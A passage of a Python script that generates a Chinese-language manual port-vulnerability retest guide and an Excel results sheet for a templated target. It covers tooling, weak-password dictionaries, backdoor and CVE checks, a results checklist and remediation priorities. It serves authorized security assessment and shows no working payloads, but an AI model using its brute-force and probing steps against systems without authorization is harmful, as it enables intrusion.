<td><b>策略边界待验证。</b>Banner 不是标准 SSH 版本串而是 "Not allowed at this time"，说明存在时间或源 IP 访问控制策略。'
    '策略本身是好事，但边界是否严密（是否只限时段不限 IP、白名单是否过宽）必须实测。</td>
<td class="c"><span class="lv lv-mid">中</span></td><td class="c"><a href="#P22">多时段多源</a></td></tr>
</tbody></table>

<h2 class="sec" id="s3">三、8090 为什么显示 OPSMESSAGING（关键澄清）</h2>
<div class="note ok">
  <h4>结论：这是端口注册名，不是协议识别结果</h4>
  <ul>
    <li>IANA 端口注册表中，<b>8090/tcp 的注册服务名为 opsmessaging，注释为 "Vehicle to station messaging"（车到站消息服务）</b>，正是你所说的"车载端口"。</li>
    <li>nmap 及多数扫描器（含 TscanPlus）在无法取得应用层特征时，会<b>按端口名做静态映射</b>直接显示 opsmessaging。它说明的是"这个端口在 IANA 里登记给了车联网消息类业务"，<b>不代表实际运行的就是车载协议</b>。</li>
    <li>8090 同时是 http-alt 的事实标准端口——Atlassian Confluence 默认就跑在 8090，Matrix identity server、各类代理与自建管理后台也大量使用该端口。</li>
    <li>所以"扫描显示车载端口、实际是 Web 服务器"两者<b>并不矛盾</b>，前者是静态端口名，后者是实测协议。复测时应按 HTTP/Web 资产处理，同时保留"车联网私有消息协议"的可能性，用第 1 步的协议探测做二选一确认。</li>
  </ul>
</div>

<h2 class="sec" id="s4">四、复测准备</h2>
<div class="note">
  <h4>环境与工具</h4>
  <ul>
    <li><b>推荐环境</b>：Kali Linux 2024+（自带 nmap / hydra / whatweb / feroxbuster / mosquitto-clients / testssl.sh）或 WSL2。</li>
    <li><b>Windows 侧</b>：自带 OpenSSH（ssh/ftp）、Nmap 官方安装包、curl、Wireshark（抓包举证）。</li>
    <li><b>字典准备</b>：users.txt（root/admin/ftp/www/anonymous）、weakpass.txt（空口令、123456、admin123、P@ssw0rd 等）、default-pass.txt（厂商出厂口令）。规模控制在 100~500 条。</li>
    <li><b>证据留存</b>：每个端口新建目录，保存命令输出、截图、pcap，命名格式 <code>P&lt;端口&gt;_&lt;步骤号&gt;_&lt;日期&gt;</code>。</li>
  </ul>
</div>
<div class="note">
  <h4>执行纪律</h4>
  <ul>
    <li>先做<b>只读探测</b>（指纹、Banner、协议判定），确认后再做交互验证，最后才是有载荷的验证。</li>
    <li>RCE 类验证优先用无害外带（DNS/HTTP 回调）或时间盲测，避免执行写文件、启进程、反弹 shell 等破坏性动作。</li>
    <li>本目标 22 端口存在访问限制策略，测试该端口时并发压到 2、间隔 10 秒，避免被判定为攻击而封禁。</li>
    <li>每完成一步立即在第六章记录表中登记结果，避免事后补记导致证据链断裂。</li>
  </ul>
</div>

<h2 class="sec" id="s5">五、逐端口手工复测手册</h2>
{''.join(secs)}

<h2 class="sec" id="s6">六、复测结果记录表</h2>
<table>
<thead><tr><th style="width:60px">端口</th><th style="width:90px">复测项</th><th>具体验证点</th><th style="width:90px">结论</th><th style="width:80px">复测人</th><th style="width:90px">时间</th><th style="width:150px">证据编号</th></tr></thead>
<tbody>
<tr><td class="c mono">21</td><td>匿名访问</td><td>anonymous 可读 / 可写</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">21</td><td>传输加密</td><td>是否支持 AUTH TLS</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">21</td><td>后门排查</td><td>6200 端口 / 笑脸后门</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">21</td><td>弱口令</td><td>字典命中情况</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">21</td><td>CVE-2015-1419</td><td>deny_file 绕过</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">22</td><td>Banner 成因</td><td>Banner 文件 / 时间策略 / 源 IP 策略</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">22</td><td>多时段对照</td><td>工作时段 vs 非工作时段</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">22</td><td>认证方式</td><td>password / publickey</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">22</td><td>弱口令</td><td>字典命中（限速 t=2）</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">22</td><td>版本</td><td>是否 &lt; 9.8p1</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8090</td><td>协议确权</td><td>HTTP / 私有车载协议</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8090</td><td>组件指纹</td><td>中间件与版本</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8090</td><td>未授权端点</td><td>actuator / swagger / druid / 后台</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8090</td><td>默认口令</td><td>后台登录</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8090</td><td>消息总线鉴权</td><td>MQTT 匿名订阅 / 发布</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8331</td><td>协议指纹</td><td>HTTP / RTSP / TLS / 私有</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8331</td><td>业务归属</td><td>进程与责任方</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8541</td><td>协议指纹</td><td>握手行为 / UDP 侧</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
<tr><td class="c mono">8541</td><td>业务归属</td><td>是否需要对外</td><td class="c">待复测</td><td class="c"></td><td class="c"></td><td class="c"></td></tr>
</tbody></table>

<h2 class="sec" id="s7">七、处置优先级与整改建议</h2>
<div class="note">
  <h4>优先级</h4>
  <ul>
    <li><b>P0（24 小时内）</b>：21 端口——若匿名可写或弱口令命中，立即关闭 21 端口，改走 SFTP。</li>
    <li><b>P0（24 小时内）</b>：8090 端口——识别出组件后，若命中历史 RCE（如 Confluence CVE-2022-26134 系列），立即打补丁并临时下线外网可达性。</li>
    <li><b>P1（一周内）</b>：8331 / 8541 归属确认，无主即关闭；22 端口策略边界收紧（源 IP 精确到 /32 或 /28）、关闭口令认证。</li>
    <li><b>P2（一个月内）</b>：全端口（1-65535，TCP + UDP）复扫一次，建立端口与进程的对应关系台账，杜绝影子端口。</li>
  </ul>
</div>
<div class="note ok">
  <h4>长效机制</h4>
  <ul>
    <li>管理面一律不直接对外：走堡垒机 + 源 IP 白名单 + 双因子。</li>
    <li>所有对外服务纳入指纹台账（组件 + 版本 + 责任人 + 对外必要性），每季度复核一次。</li>
    <li>明文协议（FTP/Telnet/HTTP 登录口）清零，统一走 SSH/TLS 通道。</li>
    <li>车联网/物联网类资产单独建册，消息总线强制客户端证书与主题级 ACL。</li>
  </ul>
</div>

<footer>{TARGET} · 端口资产手工漏洞复测技术文档 · {DATE} · 本文档仅供授权范围内安全测评使用</footer>
</div>
<script>
function cp(btn) {{
  var pre = btn.nextElementSibling;
  navigator.clipboard.writeText(pre.innerText).then(function () {{
    btn.textContent = '已复制';
    setTimeout(function () {{ btn.textContent = '复制'; }}, 1500);
  }});
}}
</script></body></html>'''
    open(path, 'w', encoding='utf-8').write(doc)
    return path


def gen_xlsx(path):
    from openpyxl import Workbook
    from openpyxl.styles import Font, PatternFill, Alignment, Border, Side
    from openpyxl.utils import get_column_letter
    wb = Workbook()
    hf = PatternFill('solid', fgColor='1F4E79')
    hfont = Font(color='FFFFFF', bold=True, size=10)
    thin = Side(style='thin', color='BFBFBF')
    bd = Border(left=thin, right=thin, top=thin, bottom=thin)
    wrap = Alignment(wrap_text=True, vertical='center')
    center = Alignment(horizontal='center', vertical='center', wrap_text=True)
    lv = {'高': PatternFill('solid', fgColor='FFC7CE'), '中': PatternFill('solid', fgColor='FFEB9C'),
          '低': PatternFill('solid', fgColor='D9E1F2')}

    ws = wb.active; ws.title = '端口概览'
    ws.append(['端口', '协议识别', 'Banner / 指纹', '初判类别', '风险等级', '关联 CVE / 关注点'])
    for p in PORTS:
        ws.append([p['port'], p['proto'], p['banner'], p['cat'], p['risk'], ''])
    for c in ws[1]:
        c.fill = hf; c.font = hfont; c.alignment = center; c.border = bd
    for i, w in enumerate([8, 16, 26, 34, 10, 46], 1):
        ws.column_dimensions[get_column_letter(i)].width = w
    for r in range(2, ws.max_row + 1):
        for c in ws[r]:
            c.border = bd; c.alignment = wrap
        if ws.cell(r, 5).value in lv:
            ws.cell(r, 5).fill = lv[ws.cell(r, 5).value]; ws.cell(r, 5).alignment = center
    ws.freeze_panes = 'A2'

    ws2 = wb.create_sheet('复测步骤清单')
    ws2.append(['端口', '步骤', '操作命令', '判定要点'])
    for it in ITEMS:
        for i, (t, c, x) in enumerate(it['steps'], 1):
            ws2.append([it['port'], t, c, x])
    for c in ws2[1]:
        c.fill = hf; c.font = hfont; c.alignment = center; c.border = bd
    for i, w in enumerate([8, 42, 82, 62], 1):
        ws2.column_dimensions[get_column_letter(i)].width = w
    for r in range(2, ws2.max_row + 1):
        for c in ws2[r]:
            c.border = bd; c.alignment = wrap
        ws2.cell(r, 3).font = Font(name='Consolas', size=9)
    ws2.freeze_panes = 'A2'

    ws3 = wb.create_sheet('结果记录')
    ws3.append(['端口', '复测项', '具体验证点', '结论(通过/不通过/不适用)', '复测人', '复测时间', '证据编号', '备注'])
    rows = [
        (21, '匿名访问', 'anonymous 可读 / 可写'), (21, '传输加密', '是否支持 AUTH TLS'),
        (21, '后门排查', '6200 端口 / 笑脸后门'), (21, '弱口令', '字典命中情况'),
        (21, 'CVE-2015-1419', 'deny_file 绕过'),
        (22, 'Banner 成因', 'Banner 文件 / 时间策略 / 源 IP 策略'), (22, '多时段对照', '工作时段 vs 非工作时段'),
        (22, '认证方式', 'password / publickey'), (22, '弱口令', '字典命中（限速 t=2）'),
        (22, '版本', '是否 < 9.8p1'),
        (8090, '协议确权', 'HTTP / 私有车载协议'), (8090, '组件指纹', '中间件与版本'),
        (8090, '未授权端点', 'actuator / swagger / druid / 后台'), (8090, '默认口令', '后台登录'),
        (8090, '消息总线鉴权', 'MQTT 匿名订阅 / 发布'),
        (8331, '协议指纹', 'HTTP / RTSP / TLS / 私有'), (8331, '业务归属', '进程与责任方'),
        (8541, '协议指纹', '握手行为 / UDP 侧'), (8541, '业务归属', '是否需要对外'),
    ]
    for r in rows:
        ws3.append([r[0], r[1], r[2], '待复测', '', '', '', ''])
    for c in ws3[1]:
        c.fill = hf; c.font = hfont; c.alignment = center; c.border = bd
    for i, w in enumerate([8, 18, 36, 22, 10, 14, 16, 30], 1):
        ws3.column_dimensions[get_column_letter(i)].width = w
    for r in range(2, ws3.max_row + 1):
        for c in ws3[r]:
            c.border = bd; c.alignment = center
    ws3.freeze_panes = 'D2'

    wb.save(path)
    return path


d1 = gen_html(os.path.join(BASE, f'端口资产手工漏洞复测技术文档_{TARGET}.html'))
d2 = gen_xlsx(os.path.join(BASE, f'端口资产复测记录表_{TARGET}.xlsx'))
print('OK')
